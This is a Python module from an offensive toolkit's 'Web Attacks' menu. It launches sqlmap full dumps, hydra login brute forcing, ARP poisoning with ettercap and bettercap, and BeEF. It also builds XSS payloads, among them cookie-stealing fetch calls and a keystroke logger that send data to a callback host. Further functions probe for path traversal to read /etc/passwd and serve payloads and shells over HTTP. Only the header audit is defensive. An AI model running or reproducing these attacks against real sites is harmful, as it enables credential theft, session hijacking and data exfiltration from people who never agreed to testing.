import os
import shlex
import time

from ..ui import render, menu
from ..ui.colors import *
from ..core.run import run, have
from ..core.errors import XiishError, ToolMissing
from ..core import platform

from . import submenu


def _ts():
    return time.strftime("%Y%m%d-%H%M%S")


def bettercap(app):
    if not have("bettercap"):
        raise ToolMissing("bettercap", "apt install bettercap")
    items = [
        ("Web UI mode", "bettercap -caplet http-ui"),
        ("HTTP request dump", "bettercap -caplet http-req-dump"),
        ("ARP spoofer+sniffer", "bettercap -caplet arp-spoof"),
        ("Plain session", "bettercap -iface eth0"),
    ]
    res = menu.select("bettercap mode", [(i[0], i[1]) for i in items], color=CYAN)
    if res[0] != "select":
        return
    label, _, cmd = items[res[1]]
    render.note(f"running: {orange(cmd)} (exit to return)")
    run(cmd, timeout=3600, capture=False)


def mitm(app):
    if not have("mitmproxy"):
        raise ToolMissing("mitmproxy", "apt install mitmproxy")
    items = [
        ("mitmproxy (interactive)", "mitmproxy"),
        ("mitmdump to session file", "mitmdump -w"),
        ("mitmweb (web UI)", "mitmweb"),
    ]
    res = menu.select("mitmproxy mode", [(i[0], i[1]) for i in items], color=CYAN)
    if res[0] != "select":
        return
    label, cmd = items[res[1]]
    if res[1] == 0:
        run("mitmproxy", timeout=3600, capture=False)
    elif res[1] == 1:
        os.makedirs(app.config.sessions_dir(), exist_ok=True)
        out = os.path.join(app.config.sessions_dir(), f"mitm-{_ts()}.flow")
        render.note(f"writing flows → {orange(out)} (Ctrl-C to stop)")
        run(f"mitmdump -w {out}", timeout=3600, capture=False)
    else:
        run("mitmweb", timeout=3600, capture=False)


def beef(app):
    if have("beef-xss"):
        r = run("service beef-xss status 2>&1 || true")
        render.panel("beef-xss", r.out.strip() or "(not started)")
        if menu.confirm("Start beef-xss now?", default_no=False):
            run("service beef-xss start", timeout=30)
            render.marker_ok("beef-xss started (http://127.0.0.1:3000/ui/panel)")
    else:
        render.warn("  beef-xss not installed (apt install beef-xss)")
    render.pause()


def sqlmap_run(app):
    if not have("sqlmap"):
        raise ToolMissing("sqlmap", "apt install sqlmap")
    url = menu.ask("Target URL (e.g. http://x/page?id=1)", default="")
    if not url:
        return
    items = [
        ("Detect injection", f"sqlmap -u '{url}' --batch"),
        ("Enumerate databases", f"sqlmap -u '{url}' --batch --dbs"),
        ("Dump tables", f"sqlmap -u '{url}' --batch -D all --tables"),
        ("Full dump", f"sqlmap -u '{url}' --batch --dump-all"),
    ]
    res = menu.select("sqlmap mode", [(i[0], "") for i in items], color=ORANGE)
    if res[0] != "select":
        return
    label, cmd = items[res[1]]
    render.note(f"running: {orange(cmd)}")
    try:
        run(cmd, timeout=900, capture=False)
    except XiishError as e:
        render.warn(f"  sqlmap ended: {e}")
    render.pause()


def nikto_run(app):
    if not have("nikto"):
        raise ToolMissing("nikto", "apt install nikto")
    url = menu.ask("Target URL", default="")
    if not url:
        return
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    out = os.path.join(app.config.sessions_dir(), f"nikto-{_ts()}.txt")
    render.note(f"scanning (saved → {orange(out)})...")
    r = run(f"nikto -h {url} -Format txt -output {out}", timeout=1200, capture=False)
    if os.path.exists(out):
        r2 = run(f"grep -c '+' {out} 2>/dev/null || true")
        render.marker_ok(f"report: {orange(out)}")
    render.pause()


def wpscan_run(app):
    if not have("wpscan"):
        raise ToolMissing("wpscan", "apt install wpscan")
    url = menu.ask("WordPress URL", default="")
    if not url:
        return
    items = [
        ("Quick (plugins/themes)", f"wpscan --url {url} --enumerate vp,vt --plugins-detection passive"),
        ("Full enumerate", f"wpscan --url {url} --enumerate --api-token ''"),
        ("Password brute (users)", f"wpscan --url {url} --passwords /usr/share/wordlists/rockyou.txt"),
    ]
    res = menu.select("wpscan mode", [(i[0], "") for i in items], color=ORANGE)
    if res[0] != "select":
        return
    label, cmd = items[res[1]]
    render.note(f"running: {orange(cmd)}")
    try:
        run(cmd, timeout=1800, capture=False)
    except XiishError as e:
        render.warn(f"  wpscan ended: {e}")
    render.pause()


def gobuster_run(app):
    if not have("gobuster"):
        raise ToolMissing("gobuster", "apt install gobuster")
    url = menu.ask("Base URL", default="")
    if not url:
        return
    wl = menu.ask("Wordlist", default="/usr/share/wordlists/dirb/common.txt")
    if not os.path.exists(wl):
        render.marker_err(f"wordlist not found: {wl}")
        render.pause()
        return
    items = [
        ("Dir brute", f"gobuster dir -u {url} -w {wl}"),
        ("DNS subdomain brute", f"gobuster dns -d {url.replace('https://','').replace('http://','').split('/')[0]} -w {wl}"),
        ("Vhost brute", f"gobuster vhost -u {url} -w {wl}"),
    ]
    res = menu.select("gobuster mode", [(i[0], "") for i in items], color=ORANGE)
    if res[0] != "select":
        return
    label, cmd = items[res[1]]
    render.note(f"running: {orange(cmd)}")
    try:
        run(cmd, timeout=1800, capture=False)
    except XiishError as e:
        render.warn(f"  gobuster ended: {e}")
    render.pause()


def ettercap(app):
    if not have("ettercap"):
        raise ToolMissing("ettercap", "apt install ettercap-graphical")
    iface = platform.default_iface() or "wlan0"
    items = [
        ("Text UI (Curses)", "ettercap -T"),
        ("Text + sniff iface", f"ettercap -T -i {iface}"),
        ("ARP poison (hosts file)", f"ettercap -T -M arp:remote -i {iface}"),
        ("GUI (needs X/KeX)", "ettercap -G"),
    ]
    res = menu.select("ettercap mode", [(i[0], "") for i in items], color=ORANGE)
    if res[0] != "select":
        return
    label, cmd = items[res[1]]
    render.warn("  ettercap needs an interface with monitor/hostapd or a target list")
    if os.path.exists("/etc/ettercap/etter.conf"):
        run("grep -E '^ec_(uid|gid)' /etc/ettercap/etter.conf | head -4")
    render.note(f"running: {orange(cmd)} (exit to return)")
    try:
        run(cmd, timeout=3600, capture=False)
    except XiishError as e:
        render.warn(f"  ettercap ended: {e}")
    render.pause()


def req_forge(app):
    """Craft and send a custom HTTP(S) request; save headers+body to sessions/."""
    if not have("curl"):
        raise ToolMissing("curl", "apt install curl")
    methods = ["GET", "POST", "PUT", "DELETE", "OPTIONS", "HEAD"]
    res = menu.select("Method", [(m, "") for m in methods], color=CYAN)
    if res[0] != "select":
        return
    method = methods[res[1]]
    url = menu.ask("Full URL", default="http://")
    if not url:
        return
    headers = menu.ask("Extra headers (comma-separated, e.g. Cookie: a=b, X-Api: 1)",
                       default="")
    body = None
    if method in ("POST", "PUT"):
        body = menu.ask("Request body (raw text, empty = none)", default="")
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    ts = _ts()
    hdrf = os.path.join(app.config.sessions_dir(), f"http-headers-{ts}.txt")
    bodyf = os.path.join(app.config.sessions_dir(), f"http-body-{ts}.txt")
    args = ["curl", "-k", "-sS", "--path-as-is", "-D", hdrf, "-o", bodyf,
            "-X", method]
    if headers:
        for h in [x.strip() for x in headers.split(",") if x.strip()]:
            args += ["-H", h]
    if body:
        tmp = os.path.join(app.config.sessions_dir(), f"post-body-{ts}.txt")
        with open(tmp, "w") as f:
            f.write(body)
        args += ["--data-binary", "@" + tmp]
    args.append(url)
    render.note(f"sending {orange(method)} {orange(url)}...")
    run(shlex.join(args), timeout=60, capture=False)
    head = open(hdrf).read() if os.path.exists(hdrf) else ""
    b = open(bodyf).read() if os.path.exists(bodyf) else ""
    lens = (len(head), len(b))
    status = head.splitlines()[0] if head else "(no response)"
    render.marker_ok(status)
    render.panel("Response headers", head, col=CYAN)
    render.panel("Response body (first 6000 bytes)", b[:6000] or "(empty)")
    render.marker_ok(f"saved → {orange(hdrf)} ({lens[0]}B)  {orange(bodyf)} ({lens[1]}B)")
    render.pause()


def xss_pack(app):
    """Select an XSS payload family; written to sessions/ for injection."""
    lib = [
        ("Baseline alert", "<script>alert(document.domain)</script>"),
        ("img onerror", "<img src=x onerror=alert(1)>"),
        ("SVG onload", "<svg/onload=alert(document.cookie)>"),
        ("Remote beacon loader", "<script src='//{LIST}/be.js'></script>"),
        ("Cookie exfil (fetch)", "<script>fetch('//{LIST}/c?k='+document.cookie)</script>"),
        ("Keylogger (1 handler)", "<script>document.onkeypress=e=>fetch('//{LIST}/k?c='+btoa(e.key))</script>"),
        ("Entity-encode bypass", "&#60;svg onload=alert(1)&#62;"),
        ("URL-encoded reflected", "%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E"),
        ("Parenthes/semicolon bypass", "<svg onload=setTimeout`alert\\u00601`>"),
        ("DOM hash sink", "javascript:fetch('//{LIST}/h?u='+location.hash)"),
    ]
    res = menu.select("XSS payload for your test page",
                      [(p[0], p[1][:42]) for p in lib], color=MAGENTA)
    if res[0] != "select":
        return
    name, payload = lib[res[1]]
    if "{LIST}" in payload:
        host = menu.ask("Callback host:port (e.g. 192.168.1.8:8080)", default="")
        if not host:
            return
        payload = payload.replace("{LIST}", host)
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    path = os.path.join(app.config.sessions_dir(), f"xss-{_ts()}.txt")
    with open(path, "w") as f:
        f.write(payload + "\n")
    render.panel(f"XSS vector — {name}", "  " + payload)
    render.marker_ok(f"saved → {orange(path)}")
    render.note("serve it with: xiish web http_stage  ·  catch cookies with: xiish exploit listener")
    render.pause()


def header_audit(app):
    """Fetch and grade a site's security headers against recommended values."""
    if not have("curl"):
        raise ToolMissing("curl", "apt install curl")
    url = menu.ask("URL to audit", default="")
    if not url:
        return
    REC = ("strict-transport-security", "content-security-policy",
           "x-frame-options", "x-content-type-options",
           "referrer-policy", "permissions-policy", "x-xss-protection")
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    hdrf = os.path.join(app.config.sessions_dir(), f"hdr-{_ts()}.txt")
    run(f"curl -k -sS -D {shlex.quote(hdrf)} -o /dev/null {url}", timeout=60)
    got = {}
    if os.path.exists(hdrf):
        for line in open(hdrf).read().splitlines():
            if ":" in line and not line.startswith(("HTTP/", "#")):
                k, v = line.split(":", 1)
                got[k.strip().lower()] = v.strip()
    rows = []
    miss = 0
    for h in REC:
        if h in got:
            rows.append((h, ok("present"), got[h][:40]))
        else:
            rows.append((h, warn("MISSING"), "-"))
            miss += 1
    render.table(["header", "status", "value"], rows)
    grade = "A" if miss == 0 else "B" if miss <= 2 else "C" if miss <= 4 else "D"
    render.marker_ok(f"hardening grade: {grade} ({miss}/7 headers missing)")
    if "server" in got:
        render.note(f"Server: {got['server'][:40]}")
    render.note(f"raw headers saved → {orange(hdrf)}")
    render.pause()


def lfi_probe(app):
    """Quick directory-traversal / LFI probe against a file parameter."""
    if not have("curl"):
        raise ToolMissing("curl", "apt install curl")
    url = menu.ask("URL with {TRA} placeholder (e.g. http://x/page.php?file={TRA})", default="")
    if not url or "{TRA}" not in url:
        render.warn("  include {TRA} where the file parameter value goes")
        render.pause()
        return
    payloads = [
        ("../../../../etc/passwd", "plain", "root:"),
        ("....//....//....//etc/passwd", "plain", "root:"),
        ("..%2f..%2f..%2f..%2fetc/passwd", "plain", "root:"),
        ("/etc/passwd", "plain", "root:"),
        ("php://filter/convert.base64-encode/resource=index.php", "b64", "php"),
        ("../../../../var/log/auth.log", "plain", "sshd"),
    ]
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    hits = 0
    for payload, kind, needle in payloads:
        prob = url.replace("{TRA}", payload)
        tmp = os.path.join(app.config.sessions_dir(), f"lfi-{_ts()}.tmp")
        run(f"curl -k -sS --path-as-is -o {shlex.quote(tmp)} --max-time 20 "
            f"{shlex.quote(prob)}", timeout=30)
        body = open(tmp).read(errors="replace") if os.path.exists(tmp) else ""
        if os.path.exists(tmp):
            os.remove(tmp)
        line = None
        if kind == "b64":
            import base64
            try:
                dec = base64.b64decode("".join(body.split()), validate=False).decode(errors="replace")
                if "<?php" in dec or "<html" in dec or "<!doctype" in dec.lower():
                    line = dec.splitlines()[0][:70]
            except Exception:
                pass
        elif needle and needle in body:
            line = body.splitlines()[0][:70]
        if line is not None:
            render.marker_ok(f"hit @ {payload}")
            render.note(f"  {line}")
            hits += 1
        else:
            render.note(f"miss @ {payload} ({len(body)})")
    render.marker_ok(f"{hits} working traversal vector(s)" if hits else "no traversal found")
    render.pause()


def hydra_web(app):
    """HTTP credential brute force with hydra."""
    if not have("hydra"):
        raise ToolMissing("hydra", "apt install hydra")
    host = menu.ask("Target host (e.g. 192.168.1.50)", default="")
    if not host:
        return
    users = menu.ask("Usernames wordlist", default="/usr/share/wordlists/fasttrack.txt")
    passes = menu.ask("Passwords wordlist", default="/usr/share/wordlists/rockyou.txt")
    if not os.path.exists(users) or not os.path.exists(passes):
        render.marker_err("wordlist missing — give full paths or 'apt install wordlists'")
        render.pause()
        return
    services = [
        ("HTTP Basic", "http-get", "/", "80"),
        ("HTTPS Basic", "https-get", "/", "443"),
        ("HTTP POST login form", "http-post-form", "", "80"),
    ]
    res = menu.select("auth type", [(s[0], "") for s in services], color=ORANGE)
    if res[0] != "select":
        return
    _, proto, path, port = services[res[1]]
    target = host
    if proto == "https-get":
        target = "https://" + host
    elif proto == "http-get":
        target = "http://" + host
    spec = ""
    if proto == "http-post-form":
        spec = menu.ask("form spec (^USER^/^PASS^ placeholders)",
                        default="/login.php:user=^USER^&pass=^PASS^:F=incorrect")
        if not spec:
            return
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    out = os.path.join(app.config.sessions_dir(), f"hydra-{_ts()}.txt")
    if proto == "http-post-form":
        svc = "http-post-form " + shlex.quote(spec if spec.startswith("/") else "/" + spec)
    else:
        svc = proto
    cmd = (f"hydra -o {shlex.quote(out)} -L {shlex.quote(users)} -P {shlex.quote(passes)} "
           f"-s {port} -f {target} {svc}")
    render.note(f"brute-forcing {orange(host)} (saved → {orange(out)})...")
    try:
        run(cmd, timeout=900, capture=False)
    except XiishError as e:
        render.warn(f"  hydra ended: {e}")
    if os.path.exists(out):
        data = open(out).read()
        render.panel("hydra results", data[:1500] or "(no creds found)")
    render.pause()


def payload_stage(app):
    """Stage a file (payload / xss beacon / shell) over HTTP on sessions/www."""
    import glob
    wd = os.path.join(app.config.sessions_dir(), "www")
    os.makedirs(wd, exist_ok=True)
    idx = os.path.join(wd, "index.html")
    hl = "<h1>xiish staging</h1><ul>"
    for name in sorted(os.listdir(wd)):
        if name != "index.html":
            hl += f'<li><a href="{name}">{name}</a></li>\n'
    with open(idx, "w") as f:
        f.write(hl + "</ul>\n")
    res = menu.select("Staging content",
                      [("All session payloads (fresh copy)", ""),
                       ("Current directory file", "")],
                      color=CYAN)
    if res[0] != "select":
        return
    if res[1] == 0:
        copied = 0
        for f in sorted(glob.glob(os.path.join(app.config.sessions_dir(), "*"))):
            if os.path.isfile(f) and os.path.basename(f) not in ("index.html",):
                run(f"cp {shlex.quote(f)} {shlex.quote(wd)}/", timeout=10)
                copied += 1
        with open(idx, "w") as fp:
            fp.write(hl)
    elif res[1] == 1:
        src = menu.ask("File to copy into the staging dir", default="")
        if src and os.path.isfile(src):
            misc = menu.ask("Serve as filename (empty = same)", default="")
            dst = os.path.join(wd, misc or os.path.basename(src))
            run(f"cp {shlex.quote(src)} {shlex.quote(dst)}", timeout=10)
    port = menu.ask("Serve on port", default=str(app.config.get("payload_port", 8080)))
    render.note(f"serving http://<device-ip>:{port}/  — see index.html")
    try:
        tmo = 15 if app.headless else 7200
        run(f"python3 -m http.server {port} --directory {shlex.quote(wd)}",
            timeout=tmo, capture=False)
    except XiishError as e:
        render.warn(f"  server stopped: {e}")
    render.pause()


def entry(app):
    return submenu(app, "Web Attacks", [
        ("HTTP request forge", "craft method/headers/body, capture", req_forge),
        ("XSS payload builder", "ready vectors, saved to sessions", xss_pack),
        ("Security header audit", "grade HSTS/CSP/frame headers", header_audit),
        ("LFI / traversal probe", "try ../-chains & php filter", lfi_probe),
        ("HTTP brute force", "hydra basic / form logins", hydra_web),
        ("Payload stage server", "serve xss/reverse files on HTTP", payload_stage),
        ("bettercap", "http-ui / req-dump / arp-spoof caplets", bettercap),
        ("mitmproxy", "interactive / dump / web", mitm),
        ("BeEF", "browser exploitation framework", beef),
        ("sqlmap", "SQL injection detection/dump", sqlmap_run),
        ("nikto", "web server scanner", nikto_run),
        ("wpscan", "WordPress scanner", wpscan_run),
        ("gobuster", "dir / dns / vhost brute", gobuster_run),
        ("ettercap", "MITM / ARP poison suite", ettercap),
    ])


ACTIONS = {
    "req": (req_forge, "craft HTTP request"),
    "xss": (xss_pack, "XSS payload builder"),
    "hdr": (header_audit, "security header audit"),
    "lfi": (lfi_probe, "LFI / traversal probe"),
    "hydra": (hydra_web, "HTTP brute force"),
    "stage": (payload_stage, "HTTP staging server"),
    "bettercap": (bettercap, "bettercap launcher"),
    "mitm": (mitm, "mitmproxy launcher"),
    "beef": (beef, "beef-xss status/start"),
    "sqlmap": (sqlmap_run, "sqlmap scan"),
    "nikto": (nikto_run, "nikto scan"),
    "wpscan": (wpscan_run, "wpscan scan"),
    "gobuster": (gobuster_run, "gobuster brute"),
    "ettercap": (ettercap, "ettercap launcher"),
}
